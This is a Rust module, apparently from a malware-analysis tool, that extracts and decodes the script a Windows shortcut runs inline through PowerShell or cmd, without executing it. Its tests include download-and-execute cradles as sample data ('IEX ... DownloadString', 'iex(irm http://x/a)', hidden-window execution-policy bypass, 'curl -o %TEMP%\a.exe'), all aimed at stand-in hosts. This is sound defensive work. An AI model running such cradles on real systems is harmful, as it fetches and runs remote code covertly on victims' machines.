//! The script a Windows shortcut runs inline through its interpreter target.
//!
//! A shortcut (`.lnk`) whose target is `powershell.exe`, `pwsh.exe` or
//! `cmd.exe` carries its program in the arguments: `-Command <script>`,
//! `-EncodedCommand <Base64 UTF-16LE>`, a positional script, or
//! `/c <commands>`. Returning that program lets a caller analyze it as the
//! script it is rather than as a string inside a binary shortcut. Nothing is
//! executed; `-File` and other indirect launches recover nothing.

use base64::{Engine as _, engine::general_purpose::STANDARD};

/// Longest argument string inspected. The shell caps shortcut arguments far
/// below this; anything longer is not a shortcut command line.
const MAX_ARGUMENTS: usize = 64 * 1024;
/// Shortest script worth analyzing on its own.
const MIN_SCRIPT: usize = 8;

/// The language of a recovered script.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
#[non_exhaustive]
pub enum Interpreter {
    /// Windows PowerShell or PowerShell 7.
    PowerShell,
    /// `cmd.exe` batch commands.
    Cmd,
}

/// A script a shortcut's interpreter target runs inline.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Script {
    /// What runs it.
    pub interpreter: Interpreter,
    /// Byte offset of the script, or of its encoded form, in the arguments.
    pub offset: usize,
    /// How it was carried: `lnk-command`, or `lnk-command/base64-utf16le`
    /// for `-EncodedCommand`.
    pub encoding: &'static str,
    /// The script text.
    pub text: String,
}

/// Which interpreter a target names, and whether its first positional
/// argument is a script (Windows PowerShell) or a file (`pwsh`).
#[derive(Clone, Copy)]
enum Host {
    WindowsPowerShell,
    Pwsh,
    Cmd,
}

/// The script `target` runs from `arguments`, if it runs one inline.
#[must_use]
pub fn extract(target: &str, arguments: &str) -> Option<Script> {
    if arguments.len() > MAX_ARGUMENTS {
        return None;
    }
    let script = match host(target)? {
        Host::WindowsPowerShell => powershell(arguments, true)?,
        Host::Pwsh => powershell(arguments, false)?,
        Host::Cmd => cmd(arguments)?,
    };
    (script.text.trim().len() >= MIN_SCRIPT).then_some(script)
}

fn host(target: &str) -> Option<Host> {
    let name = target
        .trim()
        .trim_matches('"')
        .rsplit(['\\', '/'])
        .next()?
        .to_ascii_lowercase();
    match name.strip_suffix(".exe").unwrap_or(&name) {
        "powershell" => Some(Host::WindowsPowerShell),
        "pwsh" => Some(Host::Pwsh),
        "cmd" => Some(Host::Cmd),
        _ => None,
    }
}

/// Whitespace-separated tokens and their byte offsets. A double-quoted run
/// stays inside one token, as the Windows command-line parser keeps it.
fn tokens(s: &str) -> Vec<(usize, &str)> {
    let mut out = Vec::new();
    let mut start = None;
    let mut quoted = false;
    for (i, c) in s.char_indices() {
        if c == '"' {
            quoted = !quoted;
        }
        if c.is_whitespace() && !quoted {
            if let Some(from) = start.take() {
                out.extend(s.get(from..i).map(|t| (from, t)));
            }
        } else if start.is_none() {
            start = Some(i);
        }
    }
    if let Some(from) = start {
        out.extend(s.get(from..).map(|t| (from, t)));
    }
    out
}

/// Whether `name` abbreviates `parameter` with at least `min` characters,
/// as PowerShell accepts any unambiguous prefix.
fn abbreviates(name: &str, parameter: &str, min: usize) -> bool {
    name.len() >= min && parameter.starts_with(name)
}

/// Whether a powershell.exe switch consumes the following token.
fn takes_value(name: &str) -> bool {
    matches!(name, "ep" | "ex" | "wd" | "if" | "of" | "v")
        || [
            ("executionpolicy", 3),
            ("windowstyle", 1),
            ("workingdirectory", 2),
            ("inputformat", 2),
            ("outputformat", 2),
            ("version", 2),
            ("psconsolefile", 2),
            ("configurationname", 3),
            ("settingsfile", 2),
            ("custompipename", 2),
        ]
        .iter()
        .any(|&(parameter, min)| abbreviates(name, parameter, min))
}

fn powershell(arguments: &str, positional_is_script: bool) -> Option<Script> {
    let tokens = tokens(arguments);
    let mut i = 0;
    while let Some(&(at, token)) = tokens.get(i) {
        let Some(name) = token.strip_prefix(['-', '/']) else {
            return positional_is_script.then(|| inline(arguments, at, Interpreter::PowerShell))?;
        };
        let name = name.to_ascii_lowercase();
        if name == "ec" || abbreviates(&name, "encodedcommand", 1) {
            let &(at, value) = tokens.get(i + 1)?;
            return Some(Script {
                interpreter: Interpreter::PowerShell,
                offset: at,
                encoding: "lnk-command/base64-utf16le",
                text: utf16le_base64(value.trim_matches(['"', '\''])).filter(|t| readable(t))?,
            });
        }
        if name == "c" || abbreviates(&name, "command", 3) {
            let &(at, _) = tokens.get(i + 1)?;
            return inline(arguments, at, Interpreter::PowerShell);
        }
        if abbreviates(&name, "file", 1) {
            return None;
        }
        i += if takes_value(&name) { 2 } else { 1 };
    }
    None
}

fn cmd(arguments: &str) -> Option<Script> {
    for (at, token) in tokens(arguments) {
        let lower = token.to_ascii_lowercase();
        let rest = lower.strip_prefix('/')?;
        if let Some(glued) = rest.strip_prefix(['c', 'k', 'r']) {
            // `/c` alone, or glued to its first word as in `/cpowershell`.
            let from = if glued.is_empty() {
                let after = at + token.len();
                after + arguments.get(after..)?.find(|c: char| !c.is_whitespace())?
            } else {
                at + 2
            };
            return inline(arguments, from, Interpreter::Cmd);
        }
    }
    None
}

/// The rest of `arguments` from `from`, one enclosing pair of double quotes
/// removed as both interpreters remove it.
fn inline(arguments: &str, from: usize, interpreter: Interpreter) -> Option<Script> {
    let text = arguments.get(from..)?.trim_end();
    let text = text
        .strip_prefix('"')
        .and_then(|t| t.strip_suffix('"'))
        .unwrap_or(text);
    Some(Script {
        interpreter,
        offset: from,
        encoding: "lnk-command",
        text: text.to_string(),
    })
}

fn utf16le_base64(value: &str) -> Option<String> {
    let bytes = STANDARD.decode(value).ok()?;
    let (pairs, []) = bytes.as_chunks::<2>() else {
        return None;
    };
    let units: Vec<u16> = pairs.iter().copied().map(u16::from_le_bytes).collect();
    String::from_utf16(&units).ok()
}

/// Text a person could read: no control characters beyond line breaks and tabs.
fn readable(text: &str) -> bool {
    text.chars()
        .all(|c| !c.is_control() || matches!(c, '\r' | '\n' | '\t'))
}

#[cfg(test)]
mod tests {
    use super::*;

    const PS: &str = r"%windir%\System32\WindowsPowerShell\v1.0\powershell.exe";

    fn encode(script: &str) -> String {
        let bytes: Vec<u8> = script.encode_utf16().flat_map(u16::to_le_bytes).collect();
        STANDARD.encode(bytes)
    }

    #[test]
    fn quoted_command_after_value_switches() {
        let args =
            r#"-ep bypass -w hidden -c "Invoke-Expression([Text.Encoding]::ASCII.GetString(1))""#;
        let script = extract(PS, args).unwrap();
        assert_eq!(script.interpreter, Interpreter::PowerShell);
        assert_eq!(script.encoding, "lnk-command");
        assert_eq!(
            script.text,
            "Invoke-Expression([Text.Encoding]::ASCII.GetString(1))"
        );
        assert_eq!(script.offset, args.find('"').unwrap());
    }

    #[test]
    fn encoded_command_decodes_utf16le() {
        let body = "IEX (New-Object Net.WebClient).DownloadString('http://x')";
        for switch in ["-e", "-enc", "-EncodedCommand", "/ec"] {
            let args = format!("-nop -noni {switch} {}", encode(body));
            let script = extract("powershell.exe", &args).unwrap();
            assert_eq!(script.text, body, "{switch}");
            assert_eq!(script.encoding, "lnk-command/base64-utf16le");
        }
    }

    #[test]
    fn positional_script_only_for_windows_powershell() {
        let args = "-NoProfile -WindowStyle Hidden iex(irm http://x/a)";
        assert_eq!(extract(PS, args).unwrap().text, "iex(irm http://x/a)");
        assert_eq!(
            extract(r"C:\Program Files\PowerShell\7\pwsh.exe", args),
            None
        );
    }

    #[test]
    fn file_launch_and_other_targets_recover_nothing() {
        assert_eq!(
            extract(PS, r"-ExecutionPolicy Bypass -File C:\x\run.ps1"),
            None
        );
        assert_eq!(
            extract(r"C:\Windows\System32\wscript.exe", r#""C:\x\a.vbs""#),
            None
        );
        assert_eq!(
            extract(r"C:\Program Files\App\app.exe", "-c long-option-value"),
            None
        );
        assert_eq!(extract(PS, "-c ls"), None, "too short to analyze");
    }

    #[test]
    fn cmd_slash_c_and_glued_forms() {
        let cmd = r"C:\Windows\System32\cmd.exe";
        let script = extract(cmd, r#"/q /c "start /min powershell -w h -c iex(irm x)""#).unwrap();
        assert_eq!(script.interpreter, Interpreter::Cmd);
        assert_eq!(script.text, "start /min powershell -w h -c iex(irm x)");
        assert_eq!(
            extract(cmd, "/Ccurl -o %TEMP%\\a.exe http://x")
                .unwrap()
                .text,
            "curl -o %TEMP%\\a.exe http://x"
        );
        assert_eq!(extract(cmd, "dir C:\\"), None, "no /c, nothing runs inline");
    }

    #[test]
    fn non_text_encoded_command_is_rejected() {
        let binary = STANDARD.encode([0u8, 0, 1, 0, 2, 0, 3, 0, 4, 0, 5, 0, 6, 0, 7, 0, 8, 0]);
        assert_eq!(extract(PS, &format!("-enc {binary}")), None);
        assert_eq!(extract(PS, "-enc not*base64"), None);
    }
}
